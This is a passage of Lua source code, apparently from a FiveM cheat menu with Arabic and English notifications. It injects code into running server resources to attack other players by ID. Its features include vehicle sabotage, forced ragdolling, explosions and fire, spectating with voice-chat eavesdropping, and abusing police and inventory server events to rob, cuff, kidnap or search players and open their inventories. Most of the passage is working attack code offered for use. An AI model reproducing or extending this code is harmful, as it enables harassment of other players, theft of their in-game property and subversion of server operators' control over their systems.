                                            while timer < 600000 and DoesEntityExist(vehicle) do
                                                Citizen.Wait(100)
                                                timer = timer + 100
                                                if GetVehiclePedIsTryingToEnter(targetPed) == vehicle or
                                                   GetVehiclePedIsIn(targetPed, false) == vehicle then
                                                    ClearPedTasksImmediately(targetPed)
                                                    SetPedToRagdoll(targetPed, 2000, 2000, 0, true, true, false)
                                                end
                                                SetVehicleDoorsLocked(vehicle, 10)
                                                SetVehicleEngineHealth(vehicle, -4000)
                                            end
                                        else
                                            print("Player not in vehicle")
                                        end
                                    else
                                        print("Player not found")
                                    end
                                end)
                            ]])
                            SendNotification("Success", "Vehicle bugged for player " .. targetId .. "!")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 7 then -- Hack Vehicle Player 
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                Citizen.CreateThread(function()
                                    local timer = 0
                                    SendNotification("Curse", "Vehicle curse activated for ID " .. targetId .. "! 🚗💀")
                                    while timer < 300000 do
                                        Citizen.Wait(1000)
                                        timer = timer + 1000
                                        if DoesEntityExist(targetPed) then
                                            if IsPedInAnyVehicle(targetPed, false) then
                                                local vehicle = GetVehiclePedIsIn(targetPed, false)
                                                local action = math.random(1, 10)
                                                if action == 1 then
                                                    SetVehicleEngineOn(vehicle, false, true, true)
                                                elseif action == 2 then
                                                    for i = 0, 5 do
                                                        SetVehicleDoorOpen(vehicle, i, false, false)
                                                    end
                                                elseif action == 3 then
                                                    SetVehicleAlarm(vehicle, true)
                                                    StartVehicleAlarm(vehicle)
                                                elseif action == 4 then
                                                    SetVehicleTyreBurst(vehicle, math.random(0, 5), true, 1000.0)
                                                elseif action == 5 then
                                                    local rot = GetEntityRotation(vehicle)
                                                    SetEntityRotation(vehicle, rot.x + 180, rot.y, rot.z, 2, true)
                                                elseif action == 6 then
                                                    SetVehicleCustomPrimaryColour(vehicle, math.random(0, 255), 0, math.random(0, 255))
                                                    SetVehicleCustomSecondaryColour(vehicle, 0, math.random(0, 255), 0)
                                                elseif action == 7 then
                                                    SetVehicleEngineHealth(vehicle, 100.0)
                                                elseif action == 8 then
                                                    SetVehicleLights(vehicle, 1)
                                                    SetVehicleLightMultiplier(vehicle, 0.0)
                                                elseif action == 9 then
                                                    SetVehicleRadioEnabled(vehicle, true)
                                                    SetVehicleRadioLoud(vehicle, true)
                                                elseif action == 10 then
                                                    ApplyForceToEntity(vehicle, 1, 0, 0, 10.0, math.random(-5, 5), math.random(-5, 5), 0, 0, false, true, true, false, true)
                                                end
                                                if timer % 30000 == 0 then
                                                    local messages = {
                                                        "🚗 Car still cursed! 👻",
                                                        "⚡ Vehicle malfunction! ⚡",
                                                        "🔧 Something's wrong! 🔧",
                                                        "💀 Cursed ride! 💀"
                                                    }
                                                    SendNotification("CURSE", messages[math.random(#messages)])
                                                end
                                            end
                                        end
                                    end
                                    SendNotification("End", "Vehicle curse lifted for ID " .. targetId)
                                end)
                                SendNotification("Success", "Vehicle curse on player " .. targetId)
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                end
            elseif currentSection == 202 then
                if id == 1 then
                    if item.checked then
                        isPlayerIdsEnabled = true
                        startPlayerIdThread()
                    else
                        isPlayerIdsEnabled = false
                    end
                    SendCurrentMenu()
                                elseif id == 2 then -- Spectate Player
                    if item.checked then
                        local targets = getSelectedOrInput(playerIdInput)
                        if not targets or #targets == 0 then
                            SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                            item.checked = false
                            SendCurrentMenu()
                            return
                        end

                        if #targets > 1 then
                            SendNotification("خطأ", "ميزة المراقبة تدعم لاعبًا واحدًا فقط في الوقت نفسه")
                            item.checked = false
                            SendCurrentMenu()
                            return
                        end

                        local targetId = targets[1]
                        local targetPlayer = GetPlayerFromServerId(targetId)
                        if targetPlayer == -1 then
                            SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            item.checked = false
                            SendCurrentMenu()
                            return
                        end

                        local targetPed = GetPlayerPed(targetPlayer)
                        if not (targetPed and DoesEntityExist(targetPed)) then
                            SendNotification("خطأ", "لم يتم العثور على شخصية اللاعب للمعرّف " .. targetId)
                            item.checked = false
                            SendCurrentMenu()
                            return
                        end

                        SendNotification("اللاعبين", "جارٍ مراقبة اللاعب بالمعرّف: " .. targetId .. " (تحسين الصوت)")
                        isSpectating = true
                        spectatingTarget = targetId

                        -- Audio Thread
                        Citizen.CreateThread(function()
                            while isSpectating and DoesEntityExist(targetPed) do
                                local success, err = pcall(function()
                                    if NetworkIsPlayerTalking(targetPlayer) then
                                        if SetPlayerTalkingOverride then SetPlayerTalkingOverride(targetPlayer, true) end
                                    end
                                    if SetAudioFlag then SetAudioFlag("DisableFlightMusic", true) end

                                    local targetCoords = GetEntityCoords(targetPed)
                                    for i = 0, 32 do
                                        if NetworkIsPlayerActive(i) and i ~= PlayerId() then
                                            local otherPed = GetPlayerPed(i)
                                            if DoesEntityExist(otherPed) then
                                                local otherCoords = GetEntityCoords(otherPed)
                                                local distance = GetDistanceBetweenCoords(targetCoords.x, targetCoords.y, targetCoords.z, otherCoords.x, otherCoords.y, otherCoords.z, true)
                                                if distance < 25.0 and NetworkIsPlayerTalking(i) then
                                                    if SetPlayerTalkingOverride then SetPlayerTalkingOverride(i, true) end
                                                end
                                            end
                                        end
                                    end

                                    local targetVehicle = GetVehiclePedIsIn(targetPed, false)
                                    if targetVehicle ~= 0 and SetVehicleRadioEnabled then
                                        SetVehicleRadioEnabled(targetVehicle, true)
                                    end
                                end)
                                if not success then print("Audio enhancement error: " .. tostring(err)) end
                                Citizen.Wait(200)
                            end
                        end)

                        -- Controls Thread
                        Citizen.CreateThread(function()
                            while isSpectating do
                                DisableControlAction(0, 30, true) -- A
                                DisableControlAction(0, 31, true) -- D
                                DisableControlAction(0, 32, true) -- W
                                DisableControlAction(0, 33, true) -- S
                                DisableControlAction(0, 34, true) -- Q
                                DisableControlAction(0, 35, true) -- E
                                DisableControlAction(0, 24, true) -- LMB
                                DisableControlAction(0, 25, true) -- RMB
                                Citizen.Wait(0)
                            end
                        end)

                        NetworkSetInSpectatorMode(true, targetPed)
                    else
                        if isSpectating then
                            NetworkSetInSpectatorMode(false, 0)
                            isSpectating = false
                            spectatingTarget = nil
                            SendNotification("اللاعبين", "تم إيقاف المراقبة")
                        end
                    end
                elseif id == 3 then -- Black Hole
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    SendNotification("الثقب الأسود", "جارٍ إنشاء شذوذ جاذبي للمعرّف " .. targetId)
                                    Citizen.CreateThread(function()
                                        local blackHoleTime = 0
                                        while blackHoleTime < 30 do
                                            Citizen.Wait(100)
                                            blackHoleTime = blackHoleTime + 0.1
                                            if not DoesEntityExist(targetPed) then break end
                                            local blackHolePos = GetEntityCoords(targetPed)
                                            local vehicles = GetGamePool('CVehicle')
                                            for _, vehicle in ipairs(vehicles) do
                                                local vehPos = GetEntityCoords(vehicle)
                                                local distance = #(vehPos - blackHolePos)
                                                if distance < 30.0 and distance > 2.0 then
                                                    local force = (30.0 - distance) / 30.0
                                                    local direction = (blackHolePos - vehPos) / distance
                                                    ApplyForceToEntity(
                                                        vehicle, 1,
                                                        direction.x * force * 50,
                                                        direction.y * force * 50,
                                                        direction.z * force * 50,
                                                        0, 0, 0, 0, false, true, true, false, true
                                                    )
                                                    if distance < 5.0 then
                                                        NetworkExplodeVehicle(vehicle, true, true, false)
                                                    end
                                                end
                                            end
                                        end
                                        SendNotification("الثقب الأسود", "انتهى الشذوذ الجاذبي للمعرّف " .. targetId)
                                    end)
                                else
                                    SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                                end
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 4 then -- Make Player Fall
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    SetPedToRagdoll(targetPed, 5000, 5000, 0, true, true, false)
                                    print("Player ragdolled!")
                                else
                                    print("Player not found")
                                end
                            ]])
                            SendNotification("نجاح", "تم إسقاط اللاعب " .. targetId)
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 5 then -- Explode Player ID (RISK)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                local targetCoords = GetEntityCoords(targetPed)
                                Citizen.CreateThread(function()
                                    local explosionTypes = {2, 3, 4, 5, 13, 14, 25, 32}
                                    local offsets = {
                                        {0, 0, 0},
                                        {1, 0, 0}, {-1, 0, 0},
                                        {0, 1, 0}, {0, -1, 0},
                                        {0.5, 0.5, 0}, {-0.5, -0.5, 0}
                                    }
                                    for i = 1, #offsets do
                                        local offset = offsets[i]
                                        local explosionType = explosionTypes[math.random(#explosionTypes)]
                                        local vehicle = GetVehiclePedIsIn(targetPed, false)
                                        if vehicle and vehicle ~= 0 then
                                            NetworkExplodeVehicle(vehicle, true, false, false)
                                            Citizen.Wait(100)
                                        end
                                        AddExplosion(
                                            targetCoords.x + offset[1],
                                            targetCoords.y + offset[2],
                                            targetCoords.z + offset[3],
                                            explosionType,
                                            1.0,
                                            false,
                                            true,
                                            0.0
                                        )
                                        if i % 2 == 0 then
                                            AddExplosion(
                                                targetCoords.x + offset[1],
                                                targetCoords.y + offset[2],
                                                targetCoords.z - 1.0,
                                                13,
                                                0.5,
                                                false,
                                                true,
                                                0.0
                                            )
                                        end
                                        Citizen.Wait(math.random(50, 150))
                                    end
                                    Citizen.CreateThread(function()
                                        for j = 1, 3 do
                                            StartScriptFire(
                                                targetCoords.x + math.random(-2, 2),
                                                targetCoords.y + math.random(-2, 2),
                                                targetCoords.z - 0.5,
                                                25,
                                                false
                                            )
                                            for k = 1, 5 do
                                                local smokeX = targetCoords.x + math.random(-3, 3) / 10.0
                                                local smokeY = targetCoords.y + math.random(-3, 3) / 10.0
                                                StartParticleFxLoopedAtCoord(
                                                    "exp_grd_bzgas_smoke",
                                                    smokeX, 
                                                    smokeY, 
                                                    targetCoords.z, 
                                                    0.0, 0.0, 0.0,
                                                    1.0,
                                                    false, false, false, false
                                                )
                                            end
                                            Citizen.Wait(200)
                                        end
                                    end)
                                    PlaySoundFromCoord(-1, "VEHICLES_HORNS_AMBULANCE_WARNING", targetCoords.x, targetCoords.y, targetCoords.z, 0, 0, 0, 0)
                                end)
                                SendNotification("نجاح", "تم بدء الفوضى لللاعب " .. targetId)
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 6 then -- (Spam) Make Player Falling 
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                Citizen.CreateThread(function()
                                    local timer = 0
                                    local maxTime = 300000
                                    SendNotification("السقوط الحر", "تم تفعيل السقوط الحر اللانهائي لمدة 5 دقائق للمعرّف " .. targetId .. "! 🎯")
                                    while timer < maxTime do
                                        Citizen.Wait(50)
                                        timer = timer + 50
                                        if DoesEntityExist(targetPed) then
                                            SetPedToRagdoll(targetPed, 1000, 1000, 0, true, true, false)
                                            if timer % 30000 == 0 then
                                                local timeLeft = (maxTime - timer) / 60000
                                                SendNotification("السقوط الحر", math.floor(timeLeft) .. " دقائق متبقية من السقوط الحر للمعرّف " .. targetId .. "! 💀")
                                            end
                                        else
                                            break
                                        end
                                    end
                                    SendNotification("نهاية", "انتهى تعذيب السقوط الحر للمعرّف " .. targetId)
                                end)
                                SendNotification("نجاح", "اللاعب " .. targetId .. " عالق في السقوط الحر!")
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 7 then -- Set On Fire
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                local targetCoords = GetEntityCoords(targetPed)
                                StartScriptFire(targetCoords.x, targetCoords.y, targetCoords.z - 0.5, 25, false)
                                StartEntityFire(targetPed)
                                SendNotification("نجاح", "تم إشعال النار على اللاعب " .. targetId)
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                end
            elseif currentSection == 500 then
                if id == 501 then -- Open Player Inventory
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            for _, triggerData in ipairs(foundTriggers.items) do
                                MachoInjectResource(triggerData.resource, 'TriggerServerEvent("inventory:server:OpenInventory", "otherplayer", ' .. targetId .. ')')
                            end
                            MachoMenuNotification("Players", "Opened inventory for ID: " .. targetId)
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 502 then -- Slap Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        local totalRes = GetNumResources()
                        local foundSlapResource = false
                        for i = 0, totalRes - 1 do
                            local resName = GetResourceByFindIndex(i)
                            if resName and GetResourceState(resName) == "started" then
                                local lowerName = string.lower(resName)
                                if string.find(lowerName, "littlethings") or string.find(lowerName, "slap") or string.find(lowerName, "admin") then
                                    local slapEventFound = false
                                    local checkFiles = {"client.lua", "server.lua", "shared.lua", "client/main.lua", "server/main.lua"}
                                    for _, fileName in ipairs(checkFiles) do
                                        local success, content = pcall(function() return LoadResourceFile(resName, fileName) end)
                                        if success and content and content ~= "" then
                                            local contentLower = string.lower(content)
                                            if string.find(contentLower, "slap:event") or string.find(contentLower, "slap_event") then
                                                slapEventFound = true
                                                break
                                            end
                                        end
                                    end
                                    if slapEventFound then
                                        for _, targetId in ipairs(targets) do
                                            MachoInjectResource(resName, 'TriggerEvent("Slap:Event", ' .. targetId .. ')')
                                            MachoMenuNotification("Players", "Slapped Player ID: " .. targetId)
                                        end
                                        foundSlapResource = true
                                        break
                                    end
                                end
                            end
                        end
                        if not foundSlapResource then
                            MachoMenuNotification("Error", "Slap event not found in any resource")
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 503 then -- Revive Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            for _, triggerData in ipairs(foundTriggers.items) do
                                MachoInjectResource(triggerData.resource, 'TriggerServerEvent("hospital:server:RevivePlayer", ' .. targetId .. ', false, true)')
                            end
                            TriggerServerEvent('m3-ambulancejob:triggers:client:revivePlayer')
                            MachoMenuNotification("Players", "Revived ID: " .. targetId)
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 504 then -- Search Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        local totalRes = GetNumResources()
                        local foundSearchResource = false
                        for i = 0, totalRes - 1 do
                            local resName = GetResourceByFindIndex(i)
                            if resName and GetResourceState(resName) == "started" then
                                local lowerName = string.lower(resName)
                                if string.find(lowerName, "police") then
                                    local searchEventFound = false
                                    local checkFiles = {"client.lua", "server.lua", "shared.lua", "client/main.lua", "server/main.lua"}
                                    for _, fileName in ipairs(checkFiles) do
                                        local success, content = pcall(function() return LoadResourceFile(resName, fileName) end)
                                        if success and content and content ~= "" then
                                            local contentLower = string.lower(content)
                                            if string.find(contentLower, "police:server:searchplayer") or string.find(contentLower, "searchplayer") then
                                                searchEventFound = true
                                                break
                                            end
                                        end
                                    end
                                    if searchEventFound then
                                        for _, targetId in ipairs(targets) do
                                            MachoInjectResource(resName, 'TriggerServerEvent("police:server:SearchPlayer", ' .. targetId .. ')')
                                            MachoMenuNotification("Players", "Searched Player ID: " .. targetId)
                                        end
                                        foundSearchResource = true
                                        break
                                    end
                                end
                            end
                        end
                        if not foundSearchResource then
                            MachoMenuNotification("Error", "Search event not found in any police resource")
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 505 then -- Kidnap Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        local totalRes = GetNumResources()
                        local foundKidnapResource = false
                        for i = 0, totalRes - 1 do
                            local resName = GetResourceByFindIndex(i)
                            if resName and GetResourceState(resName) == "started" then
                                local lowerName = string.lower(resName)
                                if string.find(lowerName, "police") then
                                    local kidnapEventFound = false
                                    local checkFiles = {"client.lua", "server.lua", "shared.lua", "client/main.lua", "server/main.lua"}
                                    for _, fileName in ipairs(checkFiles) do
                                        local success, content = pcall(function() return LoadResourceFile(resName, fileName) end)
                                        if success and content and content ~= "" then
                                            local contentLower = string.lower(content)
                                            if string.find(contentLower, "police:server:kidnapplayer") or string.find(contentLower, "kidnapplayer") then
                                                kidnapEventFound = true
                                                break
                                            end
                                        end
                                    end
                                    if kidnapEventFound then
                                        for _, targetId in ipairs(targets) do
                                            MachoInjectResource(resName, 'TriggerServerEvent("police:server:KidnapPlayer", ' .. targetId .. ')')
                                            MachoMenuNotification("Players", "Kidnapped Player ID: " .. targetId)
                                        end
                                        foundKidnapResource = true
                                        break
                                    end
                                end
                            end
                        end
                        if not foundKidnapResource then
                            MachoMenuNotification("Error", "Kidnap event not found in any police resource")
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 506 then -- Rob Player Advanced
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            for _, triggerData in ipairs(foundTriggers.items) do
                                local advancedRobCode = string.format([[ 
                                    local targetServerId = %d 
                                    local targetPlayer = GetPlayerFromServerId(targetServerId) 
                                    if targetPlayer ~= -1 then 
                                        local targetPed = GetPlayerPed(targetPlayer) 
                                        if targetPed ~= 0 and DoesEntityExist(targetPed) then 
                                            local playerPed = PlayerPedId() 
                                            local originalCoords = GetEntityCoords(playerPed) 
                                            local targetCoords = GetEntityCoords(targetPed) 
                                            local teleportCoords = vector3(targetCoords.x, targetCoords.y, targetCoords.z - 1.0) 
                                            SetEntityCoords(playerPed, teleportCoords.x, teleportCoords.y, teleportCoords.z, false, false, false, true) 
                                            TriggerServerEvent("police:server:RobPlayer", targetServerId) 
                                            SetEntityCoords(playerPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false, true) 
                                        end 
                                    end 
                                ]], targetId)
                                MachoInjectResource(triggerData.resource, advancedRobCode)
                            end
                            MachoMenuNotification("Players", "Advanced Rob executed for ID: " .. targetId)
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 507 then -- Cuff Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            for _, triggerData in ipairs(foundTriggers.items) do
                                MachoInjectResource(triggerData.resource, 'TriggerServerEvent("police:server:CuffPlayer", ' .. targetId .. ', true)')
                            end
                            MachoMenuNotification("Players", "Cuffed Player ID: " .. targetId)
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 508 then -- Uncuff Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            for _, triggerData in ipairs(foundTriggers.items) do
                                MachoInjectResource(triggerData.resource, 'TriggerServerEvent("police:server:CuffPlayer", ' .. targetId .. ', false)')
                            end
                            MachoMenuNotification("Players", "Uncuffed Player ID: " .. targetId)
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 509 then -- Teleport to Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    local targetCoords = GetEntityCoords(targetPed)
                                    local playerPed = PlayerPedId()
                                    SetEntityCoords(playerPed, targetCoords.x + 1.0, targetCoords.y + 1.0, targetCoords.z, false, false, false, true)
                                    MachoMenuNotification("Players", "Teleported to Player ID: " .. targetId)
                                else
                                    MachoMenuNotification("Error", "Player not found for ID " .. targetId)
                                end
                            else
                                MachoMenuNotification("Error", "Player not found for ID " .. targetId)
                            end
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 510 then -- Attach Last Car
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    local playerPed = PlayerPedId()
                                    local myLastVehicle = GetVehiclePedIsIn(playerPed, true)
                                    if myLastVehicle and myLastVehicle ~= 0 then
                                        SetEntityInvincible(myLastVehicle, true)
                                        SetVehicleBodyHealth(myLastVehicle, 50000.0)
                                        SetVehicleEngineHealth(myLastVehicle, 50000.0)
                                        SetEntityCanBeDamaged(myLastVehicle, false)
                                        SetVehicleCanBreak(myLastVehicle, false)
                                        SetVehicleStrong(myLastVehicle, true)
                                        local targetCoords = GetEntityCoords(targetPed)
                                        SetEntityCoords(myLastVehicle, targetCoords.x + 3.0, targetCoords.y + 3.0, targetCoords.z, false, false, false, true)
                                        SetEntityHeading(myLastVehicle, GetEntityHeading(targetPed))
                                        Citizen.Wait(800)
                                        local carAttachPositions = {
                                            {0.0, 0.0, 0.8, 0.0, 0.0, 0.0},
                                            {0.6, 0.3, 0.8, 0.0, 0.0, 0.0},
                                            {-0.6, 0.3, 0.8, 0.0, 0.0, 0.0},
                                            {0.6, -0.5, 0.8, 0.0, 0.0, 0.0},
                                            {-0.6, -0.5, 0.8, 0.0, 0.0, 0.0},
                                            {0.0, -0.5, 0.8, 0.0, 0.0, 0.0},
                                            {0.0, 0.8, 0.8, 0.0, 0.0, 0.0},
                                            {0.0, -1.0, 0.8, 0.0, 0.0, 0.0},
                                        }
                                        local randomSpot = carAttachPositions[math.random(#carAttachPositions)]
                                        SetEntityAsMissionEntity(myLastVehicle, true, true)
                                        NetworkRequestControlOfEntity(myLastVehicle)
                                        local controlTimeout = 0
                                        while not NetworkHasControlOfEntity(myLastVehicle) and controlTimeout < 50 do
                                            Citizen.Wait(100)
                                            NetworkRequestControlOfEntity(myLastVehicle)
                                            controlTimeout = controlTimeout + 1
                                        end
                                        AttachEntityToEntity(
                                            myLastVehicle,
                                            targetPed,
                                            GetPedBoneIndex(targetPed, 0),
                                            randomSpot[1],
                                            randomSpot[2],
                                            randomSpot[3],
                                            randomSpot[4],
                                            randomSpot[5],
                                            randomSpot[6],
                                            false,
                                            false,
                                            false,
                                            true,
                                            2,
                                            true
                                        )
                                        SetEntityAsMissionEntity(myLastVehicle, true, true)
                                        SetNetworkIdCanMigrate(NetworkGetNetworkIdFromEntity(myLastVehicle), false)
                                        Citizen.Wait(500)
                                        if not IsEntityAttached(myLastVehicle) then
                                            NetworkRequestControlOfEntity(myLastVehicle)
                                            Citizen.Wait(200)
                                            AttachEntityToEntity(myLastVehicle, targetPed, GetPedBoneIndex(targetPed, 0), 0.0, 0.0, 0.8, 0.0, 0.0, 0.0, false, false, false, true, 2, true)
                                            Citizen.Wait(300)
                                        end
                                        if not DoesEntityExist(myLastVehicle) then
                                            MachoMenuNotification("Error", "Vehicle disappeared! Try again for ID " .. targetId)
                                            return
                                        end
                                        SetEntityAlpha(myLastVehicle, 255, false)
                                        SetEntityVisible(myLastVehicle, true, false)
                                        NetworkSetEntityInvisibleToNetwork(myLastVehicle, false)
                                        Citizen.CreateThread(function()
                                            local chaosTime = 0
                                            local maxChaosTime = math.random(60, 100)
                                            while DoesEntityExist(myLastVehicle) and DoesEntityExist(targetPed) and chaosTime < maxChaosTime do
                                                Citizen.Wait(math.random(2000, 4000))
                                                chaosTime = chaosTime + 1
                                                if not DoesEntityExist(myLastVehicle) or not DoesEntityExist(targetPed) then
                                                    break
                                                end
                                                if not NetworkHasControlOfEntity(myLastVehicle) then
                                                    NetworkRequestControlOfEntity(myLastVehicle)
                                                    SetEntityAsMissionEntity(myLastVehicle, true, true)
                                                end
                                                if not IsEntityAttached(myLastVehicle) then
                                                    local currentSpot = carAttachPositions[math.random(#carAttachPositions)]
                                                    NetworkRequestControlOfEntity(myLastVehicle)
                                                    AttachEntityToEntity(myLastVehicle, targetPed, GetPedBoneIndex(targetPed, 0), currentSpot[1], currentSpot[2], currentSpot[3], currentSpot[4], currentSpot[5], currentSpot[6], false, false, false, true, 2, true)
                                                    SetEntityAsMissionEntity(myLastVehicle, true, true)
                                                end
                                                if DoesEntityExist(targetPed) and DoesEntityExist(myLastVehicle) then
                                                    if chaosTime % 6 == 0 then
                                                        NetworkRequestControlOfEntity(myLastVehicle)
                                                        Citizen.Wait(100)
                                                        DetachEntity(myLastVehicle, false, false)
                                                        Citizen.Wait(300)
                                                        local newSpot = carAttachPositions[math.random(#carAttachPositions)]
                                                        NetworkRequestControlOfEntity(myLastVehicle)
                                                        AttachEntityToEntity(myLastVehicle, targetPed, GetPedBoneIndex(targetPed, 0), newSpot[1], newSpot[2], newSpot[3], newSpot[4], newSpot[5], newSpot[6], false, false, false, true, 2, true)
                                                        SetEntityAsMissionEntity(myLastVehicle, true, true)
                                                    end
                                                    SetEntityHealth(myLastVehicle, 50000)
                                                    SetVehicleBodyHealth(myLastVehicle, 50000.0)
                                                    SetVehicleEngineHealth(myLastVehicle, 50000.0)
                                                    SetEntityInvincible(myLastVehicle, true)
                                                    if chaosTime % 3 == 0 then
                                                        StartVehicleHorn(myLastVehicle, math.random(3000, 6000), GetHashKey("HELDDOWN"), false)
                                                    end
                                                    if chaosTime % 4 == 1 then
                                                        for i = 1, math.random(6, 12) do
                                                            Citizen.CreateThread(function()
                                                                Citizen.Wait(i * 200)
                                                                if DoesEntityExist(myLastVehicle) then
                                                                    StartVehicleHorn(myLastVehicle, 300, GetHashKey("HELDDOWN"), false)
                                                                end
                                                            end)
                                                        end
                                                    end
                                                    if chaosTime % 2 == 0 then
                                                        SetVehicleLights(myLastVehicle, 2)
                                                        SetVehicleIndicatorLights(myLastVehicle, 0, true)
                                                        SetVehicleIndicatorLights(myLastVehicle, 1, true)
                                                        SetVehicleInteriorlight(myLastVehicle, true)
                                                        SetVehicleBrakeLights(myLastVehicle, true)
                                                        SetVehicleFullbeam(myLastVehicle, true)
                                                    end
                                                    if chaosTime % 3 == 0 then
                                                        SetVehicleAlarm(myLastVehicle, true)
                                                        SetVehicleAlarmTimeLeft(myLastVehicle, 8000)
                                                    end
                                                    if chaosTime % 4 == 0 then
                                                        for doorIdx = 0, 5 do
                                                            SetVehicleDoorOpen(myLastVehicle, doorIdx, false, false)
                                                            Citizen.CreateThread(function()
                                                                Citizen.Wait(math.random(300, 800))
                                                                if DoesEntityExist(myLastVehicle) then
                                                                    SetVehicleDoorShut(myLastVehicle, doorIdx, false)
                                                                end
                                                            end)
                                                        end
                                                    end
                                                    if chaosTime % 5 == 0 then
                                                        SetVehicleEngineOn(myLastVehicle, true, true, false)
                                                        ModifyVehicleTopSpeed(myLastVehicle, 150.0)
                                                    end
                                                    if chaosTime % 6 == 0 then
                                                        SetVehicleSiren(myLastVehicle, true)
                                                        Citizen.CreateThread(function()
                                                            Citizen.Wait(math.random(4000, 8000))
                                                            if DoesEntityExist(myLastVehicle) then
                                                                SetVehicleSiren(myLastVehicle, false)
                                                            end
                                                        end)
                                                    end
                                                    if chaosTime % 8 == 0 then
                                                        SetVehicleRadioEnabled(myLastVehicle, true)
                                                        SetVehicleRadioLoud(myLastVehicle, true)
                                                    end
                                                    if chaosTime % 10 == 0 then
                                                        SetEntityVelocity(myLastVehicle, math.random(-5, 5), math.random(-5, 5), math.random(-1, 3))
                                                    end
                                                end
                                            end
                                            if DoesEntityExist(myLastVehicle) and IsEntityAttached(myLastVehicle) then
                                                DetachEntity(myLastVehicle, true, true)
                                            end
                                            if DoesEntityExist(myLastVehicle) then
                                                SetEntityInvincible(myLastVehicle, false)
                                                SetEntityCanBeDamaged(myLastVehicle, true)
                                                SetVehicleCanBreak(myLastVehicle, true)
                                            end
                                        end)
                                        MachoMenuNotification("Players", "Player ID: " .. targetId .. " is now inside your car!")
                                    else
